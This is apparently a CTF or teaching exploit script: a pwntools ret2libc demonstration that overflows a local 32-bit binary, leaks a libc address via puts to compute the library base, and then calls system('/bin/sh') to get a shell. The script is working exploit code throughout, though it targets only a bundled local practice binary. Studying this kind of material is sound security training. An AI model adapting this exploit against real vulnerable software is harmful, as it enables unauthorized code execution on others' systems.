#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""ret2libc3 演示：puts 泄露 __libc_start_main，算基址，再 system。"""
from pwn import *
import os
import time

context(arch='i386', os='linux', log_level='error')

BIN = os.path.join(os.path.dirname(os.path.abspath(__file__)), '..', 'src', 'ret2libc3')
LIBC = os.path.join(os.path.dirname(os.path.abspath(__file__)), '..', 'src', 'libc.so.6')
OFFSET = 0x6c + 4
PROMPT = b'Can you find it !?'


def main():
    elf = ELF(BIN)
    libc = ELF(LIBC)
    puts_plt = elf.plt['puts']
    libc_start = elf.got['__libc_start_main']

    sh = process(BIN)
    payload1 = b'A' * OFFSET + p32(puts_plt) + p32(elf.symbols['_start']) + p32(libc_start)
    sh.sendlineafter(PROMPT, payload1)

    leak = u32(sh.recv(4))
    base = leak - libc.symbols['__libc_start_main']
    system = base + libc.symbols['system']
    binsh = base + next(libc.search(b'/bin/sh'))
    print(f'[*] leak                = {leak:#x}')
    print(f'[*] libc_base           = {base:#x}')
    print(f'[*] system              = {system:#x}')
    print(f'[*] "/bin/sh"           = {binsh:#x}')

    payload2 = b'A' * OFFSET + p32(system) + p32(0xdeadbeef) + p32(binsh)
    sh.sendlineafter(PROMPT, payload2)
    time.sleep(0.5)
    sh.sendline(b'echo; echo "uid=$(id -u)($(id -un))"; whoami; uname -m; echo __PWNED__')
    print(sh.recvrepeat(2).decode(errors='replace'))
    sh.close()


if __name__ == '__main__':
    main()
